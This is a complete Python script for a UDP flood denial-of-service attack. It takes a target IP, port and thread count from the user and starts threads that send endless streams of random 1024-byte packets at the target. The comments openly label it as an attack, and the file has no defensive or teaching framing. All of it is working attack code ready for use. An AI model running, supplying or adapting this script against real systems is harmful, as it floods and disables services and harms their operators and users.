import socket
import threading
import os

# Function to perform the attack
def attack(target_ip, target_port):
    while True:
        try:
            # Create a socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            # Send data to the target
            sock.sendto(os.urandom(1024), (target_ip, target_port))
            print(f"Attacking {target_ip}:{target_port}")
        except Exception as e:
            print(f"Error: {e}")

# Main function to start the attack
def main():
    target_ip = input("Enter target IP: ")
    target_port = int(input("Enter target port: "))
    thread_count = int(input("Enter number of threads: "))

    for _ in range(thread_count):
        thread = threading.Thread(target=attack, args=(target_ip, target_port))
        thread.start()

if __name__ == "__main__":
    main()
